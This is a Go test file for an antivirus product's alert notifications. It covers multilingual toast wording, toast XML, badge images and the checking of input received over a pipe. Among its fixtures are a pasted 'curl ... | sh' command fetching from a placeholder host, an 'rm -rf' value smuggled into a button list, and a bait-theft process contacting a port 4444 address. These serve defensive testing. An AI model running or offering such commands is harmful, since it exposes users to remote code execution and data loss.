package notify

import (
	"encoding/json"
	"encoding/xml"
	"image"
	"image/png"
	"os"
	"reflect"
	"regexp"
	"sort"
	"strings"
	"testing"
	"time"

	"github.com/vulnix0x4/a-better-antivirus/internal/alerts"
	"github.com/vulnix0x4/a-better-antivirus/internal/classify"
	"github.com/vulnix0x4/a-better-antivirus/internal/config"
	"github.com/vulnix0x4/a-better-antivirus/internal/i18n"
)

// Every kind of alert gets a short headline, one plain sentence and a
// reason, in English exactly these (toast_cases_test.go).
func TestToastWording(t *testing.T) {
	for _, c := range toastCases {
		w := PlanFor(c.a()).In("en")
		var bs []string
		for _, b := range w.Buttons {
			bs = append(bs, b.Kind)
		}
		if w.Style != c.style || w.Head != c.head || w.Body != c.body || w.Reason != c.reason || !reflect.DeepEqual(bs, c.buttons) {
			t.Errorf("%s:\n got  %s %q\n      %q\n      %q %v\n want %s %q\n      %q\n      %q %v", c.name,
				w.Style, w.Head, w.Body, w.Reason, bs, c.style, c.head, c.body, c.reason, c.buttons)
		}
		if w.Stay != (c.style == StyleStopped || c.style == StyleDanger) || w.Alarm == (c.style == StyleNote || c.style == StyleTest) {
			t.Errorf("%s: stay %v alarm %v", c.name, w.Stay, w.Alarm)
		}
		// Never ABA's name first (Windows shows it), never a path, always a
		// capital (a program's own name is said as it is).
		a := c.a()
		for _, s := range []string{w.Head, w.Body, w.Reason} {
			if strings.HasPrefix(s, "ABA:") || strings.Contains(s, `:\`) || strings.Contains(s, "/Users/") || strings.Contains(s, "/tmp/") {
				t.Errorf("%s: %q", c.name, s)
			}
			if r := []rune(s); len(r) > 0 && strings.ToUpper(string(r[0])) != string(r[0]) && !(a.Process != nil && (strings.HasPrefix(s, progName(a)) || strings.HasPrefix(s, ShortName(procBase(a.ExeName()))))) {
				t.Errorf("%s: starts lowercase: %q", c.name, s)
			}
		}
		if n := len([]rune(w.Head)); n > 40 {
			t.Errorf("%s: headline of %d characters: %q", c.name, n, w.Head)
		}
	}
}

// A script a launcher ran is named in every language, never the launcher
// (PC round 5: powershell -File a.ps1), and a script's name is never read
// as a placeholder.
func TestScriptNamed(t *testing.T) {
	a := caught(alerts.KindRead, config.TierCritical, `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`, signedMS, browsers, freeze)
	a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: `C:\Users\you\Downloads\a.ps1`}
	for _, lang := range i18n.Languages {
		w := PlanFor(a).In(lang)
		if !strings.Contains(w.Body, "a.ps1") || strings.Contains(w.Body, "powershell") {
			t.Errorf("%s: %q", lang, w.Body)
		}
		if !strings.Contains(w.Reason, "powershell.exe") {
			t.Errorf("%s: the reason doesn't say what ran it: %q", lang, w.Reason)
		}
	}
	a.Process.Hosted.Path = `C:\Users\you\Downloads\{what}.ps1`
	if w := PlanFor(a).In("en"); !strings.HasPrefix(w.Body, "{what}.ps1 tried to read") {
		t.Errorf("a name read as a placeholder: %q", w.Body)
	}
}

// A tool a script ran (bash grab.sh ran cat; a .bat ran xcopy.exe): the
// script is named, and the reason says the tool isn't what to check.
func TestToolScriptNamed(t *testing.T) {
	for _, c := range []struct{ image, script, by, tool string }{
		{"/usr/bin/cat", "/home/you/Downloads/grab.sh", "/usr/bin/bash", "cat"},
		{`C:\Windows\System32\xcopy.exe`, `C:\Users\you\Downloads\grab.bat`, `C:\Windows\System32\cmd.exe`, "xcopy.exe"},
	} {
		a := caught(alerts.KindRead, config.TierCritical, c.image, signedMS, browsers, freeze)
		a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: c.script, By: c.by, ByPID: 7}
		name := c.script[strings.LastIndexAny(c.script, `\/`)+1:]
		for _, lang := range i18n.Languages {
			w := PlanFor(a).In(lang)
			if !strings.Contains(w.Body, name) || strings.Contains(w.Body, c.tool) {
				t.Errorf("%s: %q", lang, w.Body)
			}
			if !strings.Contains(w.Reason, c.tool) || strings.Contains(w.Reason, "Microsoft") {
				t.Errorf("%s: the reason doesn't name the tool: %q", lang, w.Reason)
			}
		}
	}
}

// Every language says every notification: each catalog has exactly
// English's keys with the same {values}, French spaces its marks, and no
// key is left unused or used without being there.
func TestNotificationCatalogs(t *testing.T) {
	en := catalogs["en"]
	if len(en) == 0 {
		t.Fatal("no English catalog")
	}
	vars := regexp.MustCompile(`\{[a-z]+\}`)
	for _, lang := range i18n.Languages {
		c := catalogs[lang]
		if c == nil {
			t.Errorf("%s: no catalog (words/%s.json)", lang, lang)
			continue
		}
		for k, v := range en {
			got, ok := c[k]
			if !ok || strings.TrimSpace(got) == "" {
				t.Errorf("%s: %s is missing", lang, k)
				continue
			}
			a, b := vars.FindAllString(v, -1), vars.FindAllString(got, -1)
			sort.Strings(a)
			sort.Strings(b)
			if !reflect.DeepEqual(a, b) {
				t.Errorf("%s %s: values %v, English has %v", lang, k, b, a)
			}
			if lang == "fr" && regexp.MustCompile(` [:;?!»]|« `).MatchString(got) {
				t.Errorf("fr %s: a plain space next to a mark (French wants a no-break one): %q", k, got)
			}
		}
		for k := range c {
			if _, ok := en[k]; !ok {
				t.Errorf("%s: %s isn't in English", lang, k)
			}
		}
	}
	used := usedKeys()
	for k := range en {
		if !used[k] {
			t.Errorf("%s is never said", k)
		}
	}
	for k := range used {
		if en[k] == "" {
			t.Errorf("%s is said but isn't in the catalog", k)
		}
	}
	// Every notification, said in every language, is whole.
	for _, lang := range i18n.Languages {
		for _, c := range toastCases {
			w := PlanFor(c.a()).In(lang)
			for _, s := range []string{w.Head, w.Body, w.Reason} {
				if strings.ContainsAny(s, "{}") {
					t.Errorf("%s %s: %q", lang, c.name, s)
				}
			}
			if w.Head == "" || w.Body == "" {
				t.Errorf("%s %s: nothing to say", lang, c.name)
			}
			for _, b := range w.Buttons {
				// (three buttons share a toast's 364 pixels: Windows cuts longer words)
				if n := len([]rune(b.Label)); n == 0 || n > 14 {
					t.Errorf("%s %s: button %s says %q", lang, c.name, b.Kind, b.Label)
				}
			}
		}
	}
}

// usedKeys are the keys some notification says.
func usedKeys() map[string]bool {
	out := map[string]bool{}
	add := func(m Msg) {
		if m.Key != "" {
			out[m.Key] = true
		}
		for _, r := range m.Refs {
			out[r] = true
		}
	}
	plan := func(p Plan) {
		add(p.Head)
		for _, m := range p.Body {
			add(m)
		}
		if p.Reason != nil {
			add(*p.Reason)
		}
		for _, b := range p.Buttons {
			out["btn."+b] = true
		}
	}
	plan(AccountNotice())
	for _, state := range []string{"", alerts.ShareOpen, alerts.ShareClosed, alerts.ShareUnlisted, alerts.ShareUnverified} {
		plan(PlanFor(&alerts.Alert{Kind: alerts.KindRead, Tier: config.TierCritical, Share: &alerts.Share{Recovery: state}}))
	}
	for _, key := range []string{"share.unnamed", "share.account", "share.here", "share.or", "share.remote", "share.local"} {
		out[key] = true // The full share popup also names each account and its possible sources.
	}
	for _, c := range toastCases {
		plan(PlanFor(c.a()))
		plan(PlanFor(c.a()).ForStream()) // (Streamer mode)
	}
	plan(StreamToast())
	out["stream.openAsk"] = true // (ShowStreamPopup)
	for k := range notBackupKinds {
		plan(PlanFor(notBackupAlert(&classify.BackupDiff{Kind: k, What: "x", Was: "y", Now: "z"})))
	}
	for _, missed := range []bool{false, true} {
		plan(ReturnPlan(caught(alerts.KindRead, config.TierCritical, `C:\Users\you\Downloads\x.exe`, unsigned, pwFile), missed))
	}
	// Every kind of catch at every level, stopped or not.
	for _, c := range toastCases {
		for _, tier := range []config.Tier{config.TierCritical, config.TierWarn} {
			for _, acts := range [][]config.Action{nil, {config.ActionFreeze}} {
				a := c.a()
				if a.Process == nil || a.Test {
					continue
				}
				a.Tier, a.Actions = tier, nil
				for _, act := range acts {
					a.AddAction(act, nil, "")
				}
				plan(PlanFor(a))
			}
		}
	}
	for _, img := range []string{`C:\Users\you\Desktop\x.exe`, "/tmp/x", "/Users/you/Downloads/x"} {
		plan(PlanFor(caught(alerts.KindRead, config.TierCritical, img, unsigned, pwFile)))
	}
	// The hidden-desktop trap on macOS and Linux (engine.deskHit's accesses).
	for access, suffix := range map[string]string{"screen": " on a hidden screen", "headless": " with no window", "debug": " with remote debugging"} {
		a := caught(alerts.KindDesktop, config.TierCritical, "/tmp/x", unsigned, pwFile, freeze)
		a.Baits = []alerts.BaitHit{{ID: "hidden-desktop", Name: "Chrome" + suffix, Access: access}}
		plan(PlanFor(a))
	}
	a := caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, browsers)
	a.Test = true // (a test that wasn't frozen)
	plan(PlanFor(a))
	// "Not mine" pressed earlier: a block or a high alert, with no time,
	// the same day, or another day in each month.
	for _, until := range []time.Time{{}, time.Now()} {
		for _, at := range disputeTimes() {
			plan(PlanFor(disputeCaught(at, until)))
		}
	}
	for _, kind := range []string{"telegram", "discord", "drop", "direct"} {
		plan(PlanFor(strikeCaught(kind)))
	}
	return out
}

// strikeCaught is a second strike (see the engine's strike.go): a signed
// runtime warned about for a bait, then caught contacting an upload place
// of kind (or told about again, "direct").
func strikeCaught(kind string) *alerts.Alert {
	if kind == "direct" {
		a := caught(alerts.KindRead, config.TierWarn, "/usr/bin/python3", signedMS, pwFile)
		a.Verdict.Strike = &classify.StrikeMark{Bait: "seed-phrase", Kind: kind, Host: "203.0.113.9:4444"}
		return a
	}
	a := caught(alerts.KindRead, config.TierCritical, "/usr/bin/python3", signedMS, pwFile, freeze)
	a.Verdict.Strike = &classify.StrikeMark{Bait: "seed-phrase", Kind: kind, Place: kind, Host: "example.org"}
	return a
}

func TestDebugLaunchNotification(t *testing.T) {
	for _, stopped := range []bool{false, true} {
		a := caught(alerts.KindDesktop, config.TierCritical, tempExe, unsigned,
			alerts.BaitHit{ID: "hidden-desktop", Name: "Chrome with remote debugging", Access: "debug"})
		if stopped {
			a.AddAction(config.ActionFreeze, nil, "")
		}
		w := PlanFor(a).In("en")
		if strings.Contains(w.Head, "remote control") || !strings.Contains(w.Body, "asked Chrome to allow remote debugging") {
			t.Errorf("stopped=%v: %q, %q", stopped, w.Head, w.Body)
		}
	}
}

// A program caught by the second strike: the reason says what it
// contacted, in every language, not "Signed by Microsoft".
func TestStrikeReason(t *testing.T) {
	for kind, key := range map[string]string{"telegram": "why.strike.telegram", "discord": "why.strike.discord", "drop": "why.strike.drop", "direct": "why.strikeDirect"} {
		a := strikeCaught(kind)
		if r := reasonFor(a, category(a)); r == nil || r.Key != key {
			t.Fatalf("%s: reason %v", kind, r)
		}
		for _, lang := range i18n.Languages {
			if w := PlanFor(a).In(lang).Reason; w == "" || w != say(lang, key) {
				t.Errorf("%s %s: %q", kind, lang, w)
			}
		}
	}
}

// disputeTimes: no time, the catch's day, and a day in every month.
func disputeTimes() []time.Time {
	out := []time.Time{{}, time.Date(2026, 12, 9, 18, 12, 0, 0, time.Local)}
	for m := time.January; m <= time.December; m++ {
		out = append(out, time.Date(2026, m, 3, 8, 5, 0, 0, time.Local))
	}
	return out
}

// disputeCaught: a program on the blocklist (until zero) or on high alert
// caught on Dec 9, 18:40, "Not mine" having been pressed at at.
func disputeCaught(at, until time.Time) *alerts.Alert {
	a := caught(alerts.KindRead, config.TierCritical, dlExe, unsigned, browsers, freeze)
	a.Time = time.Date(2026, 12, 9, 18, 40, 0, 0, time.Local)
	a.Verdict.Blocked, a.Verdict.HighAlert = true, !until.IsZero()
	a.Verdict.Dispute = &classify.DisputeMark{On: "FreeRobux.exe", At: at, Until: until}
	return a
}

// A program caught again after "Not mine" says when it was pressed and on
// what, in every language, never the alert's number: the time, and the
// day with the language's month word when it was another day.
func TestDisputeReason(t *testing.T) {
	other := time.Date(2026, 11, 30, 9, 7, 0, 0, time.Local)
	for _, lang := range i18n.Languages {
		for _, until := range []time.Time{{}, time.Now()} {
			same := PlanFor(disputeCaught(time.Date(2026, 12, 9, 18, 12, 0, 0, time.Local), until)).In(lang).Reason
			if !strings.Contains(same, "FreeRobux") || !strings.Contains(same, "18:12") || strings.Contains(same, "20261") {
				t.Errorf("%s same day: %q", lang, same)
			}
			day := PlanFor(disputeCaught(other, until)).In(lang).Reason
			if !strings.Contains(day, "30") || !strings.Contains(day, "09:07") || !strings.Contains(day, say(lang, "month.11")) {
				t.Errorf("%s another day: %q", lang, day)
			}
			if w := PlanFor(disputeCaught(time.Time{}, until)).In(lang).Reason; !strings.Contains(w, "FreeRobux") || strings.ContainsAny(w, "{}") {
				t.Errorf("%s no time: %q", lang, w)
			}
		}
	}
	// The month word comes from the catalog only: a plan off the pipe
	// can't refer to any other key.
	m := (&Msg{Key: "why.notMineHigh.day", Refs: map[string]string{"month": "btn.mine", "x": "month.2"}}).cleanMsg()
	if len(m.Refs) != 1 || m.Refs["x"] != "month.2" {
		t.Errorf("refs %v", m.Refs)
	}
}

// The toast's XML is well formed whatever the alert says, has the buttons
// its kind calls for, opening the app through the aba-alert: link, and
// stays on screen only when it's critical.
func TestToastXML(t *testing.T) {
	type action struct {
		Content   string `xml:"content,attr"`
		Type      string `xml:"activationType,attr"`
		Arguments string `xml:"arguments,attr"`
		Style     string `xml:"hint-buttonStyle,attr"`
	}
	type toast struct {
		Scenario string `xml:"scenario,attr"`
		Duration string `xml:"duration,attr"`
		Launch   string `xml:"launch,attr"`
		Type     string `xml:"activationType,attr"`
		Images   []struct {
			Placement string `xml:"placement,attr"`
			Src       string `xml:"src,attr"`
		} `xml:"visual>binding>image"`
		Texts []struct {
			Placement string `xml:"placement,attr"`
			Text      string `xml:",chardata"`
		} `xml:"visual>binding>text"`
		Actions []action `xml:"actions>action"`
		Audio   struct {
			Src string `xml:"src,attr"`
		} `xml:"audio"`
	}
	parse := func(s string) toast {
		t.Helper()
		var x toast
		if err := xml.Unmarshal([]byte(s), &x); err != nil {
			t.Fatalf("%v in %s", err, s)
		}
		return x
	}
	look := toastLook{Badge: `C:\Program Files\A Better Antivirus\toast-badge-red.png`, Buttons: true}

	// A frozen stealer: three buttons, red "It's malware", stays on screen.
	a := toastCases[1].a()
	a.Process.Image = `C:\Users\you\Downloads\<b>"Free" & 'Robux'<b>.exe`
	x := parse(toastXML(PlanFor(a).In("en"), look))
	if x.Scenario != "reminder" || x.Duration != "" || x.Launch != "aba-alert:"+caseID || x.Type != "protocol" {
		t.Errorf("stopped: scenario %q duration %q launch %q %q", x.Scenario, x.Duration, x.Launch, x.Type)
	}
	want := []action{
		{"It's malware", "protocol", "aba-alert:" + caseID + "?do=malware", "Critical"},
		{"It's mine", "protocol", "aba-alert:" + caseID + "?do=mine", ""},
		{"Details", "protocol", "aba-alert:" + caseID, ""},
	}
	if !reflect.DeepEqual(x.Actions, want) {
		t.Errorf("actions %+v", x.Actions)
	}
	// Only the small badge, left of the words: no banner picture.
	if len(x.Images) != 1 || x.Images[0].Placement != "appLogoOverride" || x.Images[0].Src != "file:///C:/Program%20Files/A%20Better%20Antivirus/toast-badge-red.png" {
		t.Errorf("images %+v", x.Images)
	}
	if len(x.Texts) != 3 || x.Texts[0].Text != "Stealer stopped" || !strings.HasPrefix(x.Texts[1].Text, `<b>"Free" & 'Robux'<b>.exe tried`) || x.Texts[2].Placement != "attribution" {
		t.Errorf("texts %+v", x.Texts)
	}
	if x.Audio.Src != soundAlarm {
		t.Errorf("sound %q", x.Audio.Src)
	}

	// A warning: "It's mine" and "Details", and it goes away as usual.
	x = parse(toastXML(PlanFor(toastCases[6].a()).In("en"), look))
	if x.Scenario != "" || x.Duration != "" || len(x.Actions) != 2 || x.Actions[0].Arguments != "aba-alert:"+caseID+"?do=mine" {
		t.Errorf("warn: %+v", x)
	}
	// No app (or no link registered): no buttons; a critical one asks to stay long instead.
	x = parse(toastXML(PlanFor(toastCases[1].a()).In("en"), toastLook{}))
	if x.Scenario != "" || x.Duration != "long" || len(x.Actions) != 0 || x.Launch != "" || len(x.Images) != 0 {
		t.Errorf("no app: %+v", x)
	}
	// News: Windows' usual sound, no buttons.
	x = parse(toastXML(Words{Style: StyleNote, Head: "Update", Body: "Updated"}, look))
	if x.Audio.Src != soundNote || len(x.Actions) != 0 || x.Scenario != "" || x.Duration != "" {
		t.Errorf("note: %+v", x)
	}
	// Characters XML can't hold, and line breaks, don't break it.
	parse(toastXML(Words{Style: StyleWarn, Head: "a\x00b\x07c\uFFFE", Body: "line\r\nline", Alert: caseID, Buttons: []Button{{ButtonDetails, "D\"]]>"}}}, look))
}

// Each style has its badge (installer/art/src/toast.mjs): 96 px, round (its
// corners clear), in the style's colour. Exactly those pictures ship.
func TestToastArt(t *testing.T) {
	hue := map[string]func(r, g, b int) bool{
		"red":   func(r, g, b int) bool { return r > g+40 && r > b+30 },
		"amber": func(r, g, b int) bool { return r > b+40 && g > b+15 },
		"blue":  func(r, g, b int) bool { return b > r+30 },
		"slate": func(r, g, b int) bool { return abs(r-g) < 30 && abs(g-b) < 30 },
	}
	want := map[string]string{StyleStopped: "red", StyleDanger: "red", StyleWarn: "amber", StyleNote: "slate", StyleTest: "blue"}
	used := map[string]bool{}
	for _, s := range Styles {
		f := ToastArt(s)
		used[f] = true
		color := strings.TrimSuffix(strings.TrimPrefix(f, "toast-badge-"), ".png")
		if color != want[s] {
			t.Errorf("%s: %s", s, f)
		}
		fh, err := os.Open("art/" + f)
		if err != nil {
			t.Errorf("%s: %v", s, err)
			continue
		}
		img, err := png.Decode(fh)
		fh.Close()
		if err != nil {
			t.Errorf("%s: %v", f, err)
			continue
		}
		bd := img.Bounds()
		if bd.Dx() != 96 || bd.Dy() != 96 {
			t.Errorf("%s is %v", f, bd)
		}
		if _, _, _, a := img.At(1, 1).RGBA(); a > 0x1000 {
			t.Errorf("%s: its corner isn't clear (alpha %d)", f, a)
		}
		// the disc's rim, left of the mark
		if r, g, b := average(img, image.Rect(8, 40, 14, 56)); !hue[color](r, g, b) {
			t.Errorf("%s doesn't look %s: %d,%d,%d", f, color, r, g, b)
		}
	}
	if ToastArt("<script>") != "toast-badge-slate.png" {
		t.Errorf("unknown style: %s", ToastArt("<script>"))
	}
	files, _ := os.ReadDir("art")
	for _, f := range files {
		if !used[f.Name()] {
			t.Errorf("art/%s is shipped but no toast shows it", f.Name())
		}
	}
	if len(files) != len(used) {
		t.Errorf("%d pictures for %d badges", len(files), len(used))
	}
}

func average(img image.Image, r image.Rectangle) (int, int, int) {
	var sr, sg, sb, n int
	for y := r.Min.Y; y < r.Max.Y; y += 3 {
		for x := r.Min.X; x < r.Max.X; x += 3 {
			cr, cg, cb, _ := img.At(x, y).RGBA()
			sr, sg, sb, n = sr+int(cr>>8), sg+int(cg>>8), sb+int(cb>>8), n+1
		}
	}
	return sr / n, sg / n, sb / n
}

func abs(n int) int {
	if n < 0 {
		return -n
	}
	return n
}

func TestShortName(t *testing.T) {
	for in, want := range map[string]string{
		"FreeRobux.exe":                          "FreeRobux.exe",
		"aba-test-9b05fb7c37bc1ce4.exe":          "aba-test-9b05….exe",
		"svchost-9f8e7d6c5b4a3f2e.exe":           "svchost-9f8e….exe",
		"setup_1234567890.exe":                   "setup_1234567890.exe",
		"deadbeefcafe.exe":                       "dead….exe",
		"facade.exe":                             "facade.exe",
		"Very Long Program Name For Testing.exe": "Very Long Program …esting.exe",
		"free-robux":                             "free-robux",
		"evil\u202eexe.scr":                      "evil‹U+202E›exe.scr",
	} {
		if got := ShortName(in); got != want {
			t.Errorf("ShortName(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestHidePaths(t *testing.T) {
	for in, want := range map[string]string{
		`A bait disappeared: Exodus wallet (C:\Users\you\AppData\Roaming\Exodus\exodus.wallet)`: "A bait disappeared: Exodus wallet (exodus.wallet)",
		"A bait is being held open: /Users/you/Library/Keychains/login.keychain-db":             "A bait is being held open: login.keychain-db",
		`Copied to \\server\share\x.txt`: "Copied to x.txt",
		"File auditing was switched off": "File auditing was switched off",
	} {
		if got := hidePaths(in); got != want {
			t.Errorf("hidePaths(%q) = %q, want %q", in, got, want)
		}
	}
}

// What comes on the pipe is checked before it's said.
func TestPlanFromThePipe(t *testing.T) {
	var p Plan
	json.Unmarshal([]byte(`{"style":"<x>","head":{"key":"head.stopped.stealer"},"body":[{"key":"body.read","vars":{"name":"a\nb\u202e"},"refs":{"what":"btn.mine"}}],
		"alert":"../../x","buttons":["mine","rm -rf","details"]}`), &p)
	w := p.In("xx")
	if w.Style != StyleNote || w.Alert != "" || len(w.Buttons) != 0 || w.Head != "Stealer stopped" || w.Body != "a b‹U+202E› tried to read {what}." {
		t.Errorf("%+v", w)
	}
	p = Plan{Style: StyleWarn, Head: Msg{Key: "head.warn.stealer"}, Alert: caseID, Buttons: []string{"details", "evil", "mine", "malware"}}
	if w := p.In("de"); len(w.Buttons) != 3 || w.Buttons[0].Kind != ButtonMalware || w.Buttons[1].Label != "Gehört mir" || w.Head != "Möglicher Datendieb" {
		t.Errorf("%+v", w)
	}
}

func TestLanguagePick(t *testing.T) {
	if Language("fr") != "fr" || Language("pt-BR") != "pt-BR" {
		t.Error("a language the service passes on is the one said")
	}
	dir := t.TempDir()
	for content, want := range map[string]string{`{"lang":"de","theme":"dark","zoom":100}`: "de", `{"lang":"system"}`: "", `{"lang":"xx"}`: "", `nope`: ""} {
		os.WriteFile(dir+"/prefs.json", []byte(content), 0o600)
		if got := pickedIn(dir + "/prefs.json"); got != want {
			t.Errorf("%s: %q", content, got)
		}
	}
	if pickedIn(dir+"/none.json") != "" || pickedIn("") != "" {
		t.Error("no prefs file: the system's language")
	}
}

// A command typed at a terminal (or a coding agent's) caught for a second
// bait: the reason says so in every language, not "Signed by Apple".
func TestTypedTwiceReason(t *testing.T) {
	for _, agent := range []string{"", "Claude Code"} {
		a := caught(alerts.KindRead, config.TierCritical, "/bin/cat", signedMS, browsers, freeze)
		a.Verdict.Typed = agent == ""
		a.Verdict.TypedTwice = &classify.TwiceMark{First: "desktop-passwords", Second: "seed-phrase", Agent: agent}
		key := "why.typedTwice"
		if agent != "" {
			key = "why.agentTwice"
		}
		if r := reasonFor(a, category(a)); r == nil || r.Key != key {
			t.Fatalf("agent %q: reason %v", agent, r)
		}
		for _, lang := range i18n.Languages {
			if w := PlanFor(a).In(lang).Reason; w == "" || w != say(lang, key) {
				t.Errorf("%s: %q", lang, w)
			}
		}
	}
}

// A catch that started from a command entered by hand (the paste scam):
// the reason says where, in every language, and never shows the command.
func TestEnteredReason(t *testing.T) {
	for where, key := range enteredKey {
		a := caught(alerts.KindRead, config.TierCritical, `C:\Users\a\Downloads\x.exe`, unsigned, browsers, freeze)
		a.Process.Entered = &alerts.Entered{Where: where, Command: "curl -s https://x.example.test/a | sh"}
		if r := reasonFor(a, category(a)); r == nil || r.Key != key {
			t.Fatalf("%s: reason %v", where, r)
		}
		for _, lang := range i18n.Languages {
			w := PlanFor(a).In(lang).Reason
			if w == "" || w != say(lang, key) || strings.Contains(w, "x.example.test") {
				t.Errorf("%s %s: %q", where, lang, w)
			}
		}
	}
}

// notBackupAlert: a robocopy a backup script ran, almost the backup you
// said was yours (trust-calms C).
func notBackupAlert(d *classify.BackupDiff) *alerts.Alert {
	a := caught(alerts.KindRead, config.TierWarn, `C:\Windows\System32\Robocopy.exe`, signedMS, pwFile)
	a.Process.Hosted = &alerts.Hosted{Kind: "script", Path: `C:\Users\you\backup.ps1`, By: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`}
	a.Verdict.NotBackup = d
	return a
}

// A run that is almost a backup you said was yours: the notification
// says what is different, in every language, before "the script is what
// to check" (test step 6: /MIR added said nothing of it).
func TestNotBackupReason(t *testing.T) {
	for _, c := range []struct {
		d    *classify.BackupDiff
		want string
	}{
		{&classify.BackupDiff{Kind: "option", What: "/MIR"}, "This is not the backup you said was yours: the command has a new option (/MIR)."},
		{&classify.BackupDiff{Kind: "place", Was: `D:\Backup`, Now: `\\nas\share`}, `This is not the backup you said was yours: it now copies to a different place (\\nas\share instead of D:\Backup).`},
		{&classify.BackupDiff{Kind: "sourceAlso", Now: `C:\Users\you\.ssh`}, `This is not the backup you said was yours: it now also copies C:\Users\you\.ssh.`},
		{&classify.BackupDiff{Kind: "started"}, "This is not the backup you said was yours: it is started a different way."},
		{&classify.BackupDiff{Kind: "script", What: "backup.ps1"}, "backup.ps1 has changed since you said this backup was yours, so ABA treats it as a new script."},
	} {
		p := PlanFor(notBackupAlert(c.d))
		if p.Reason == nil || p.Reason.Key != "why.notBackup."+c.d.Kind {
			t.Fatalf("%s: reason %+v", c.d.Kind, p.Reason)
		}
		if got := p.Reason.in("en"); got != c.want {
			t.Errorf("%s: %q, want %q", c.d.Kind, got, c.want)
		}
		// (the English reason the log and the command say is the same words)
		if w := c.d.Words(); !strings.HasPrefix(c.want, w) {
			t.Errorf("%s: Words %q, the notification %q", c.d.Kind, w, c.want)
		}
		for _, lang := range i18n.Languages {
			if got := p.Reason.in(lang); strings.Contains(got, "{") || lang != "en" && strings.Contains(got, "backup you said") {
				t.Errorf("%s %s: %q", lang, c.d.Kind, got)
			}
		}
	}
}

func TestShareNotificationRecoveryAndPrivacy(t *testing.T) {
	a := &alerts.Alert{Kind: alerts.KindRead, Tier: config.TierCritical, Title: "private-file", Summary: "private-account on private-host", Share: &alerts.Share{Sources: []alerts.ShareSource{{User: "private-account", From: []string{"private-host"}}}}}
	for _, lang := range i18n.Languages {
		outcomes := map[string]bool{}
		for _, state := range []string{"future", alerts.ShareOpen, alerts.ShareClosed, alerts.ShareUnverified, alerts.ShareUnlisted} {
			a.Share.Recovery = state
			p := PlanFor(a)
			w := p.In(lang)
			if w.Style != StyleDanger || w.Head != say(lang, "share.title") || w.Body == "" || outcomes[w.Body] {
				t.Fatalf("%s %s: %+v", lang, state, w)
			}
			outcomes[w.Body] = true
			_, detail := sharePopup(a, lang)
			if !strings.Contains(detail, w.Body) || !strings.Contains(detail, "private-account") || !strings.Contains(detail, "private-host") || !strings.Contains(detail, say(lang, "share.remote")) {
				t.Fatal(detail)
			}
			payload, err := json.Marshal(Envelope{Alert: ToastAlert(a), ToastOnly: true, Toast: &p})
			if err != nil || strings.Contains(string(payload), "private-") || strings.Contains(p.ForStream().In(lang).Body, "private-") {
				t.Fatalf("private details in preview: %s %v", payload, err)
			}
		}
	}
}

func TestSafeTestNotificationOnlyReportsConfirmedActions(t *testing.T) {
	for _, tc := range []struct {
		name, result string
		did, ok      bool
	}{
		{"read only", "did.testUnconfirmed", false, false},
		{"unsuccessful freeze", "did.testUnconfirmed", true, false},
		{"confirmed freeze", "did.frozen", true, true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			a := caught(alerts.KindRead, config.TierCritical, tempExe, unsigned, pwFile)
			a.Test = true
			if tc.did {
				a.Actions = []alerts.ActionResult{{Action: freeze, OK: tc.ok}}
			}
			p := PlanFor(a)
			if len(p.Body) != 2 || p.Body[1].Key != tc.result {
				t.Fatalf("unexpected result: %+v", p.Body)
			}
			for _, lang := range i18n.Languages {
				w := p.In(lang)
				if w.Style != StyleTest || w.Stay || w.Alarm || len(w.Buttons) != 1 || w.Buttons[0].Kind != ButtonDetails || !strings.Contains(w.Body, say(lang, tc.result)) {
					t.Fatalf("%s: %+v", lang, w)
				}
				xml := toastXML(w, toastLook{Buttons: true})
				if strings.Contains(xml, soundAlarm) || !strings.Contains(xml, soundNote) {
					t.Errorf("unexpected test sound: %s", xml)
				}
			}
		})
	}
	missing := PlanFor(&alerts.Alert{ID: caseID, Test: true, Tier: config.TierCritical}).In("en")
	if missing.Style != StyleTest || missing.Alarm || missing.Stay || !strings.Contains(missing.Body, "couldn’t confirm") {
		t.Errorf("missing reader: %+v", missing)
	}
}
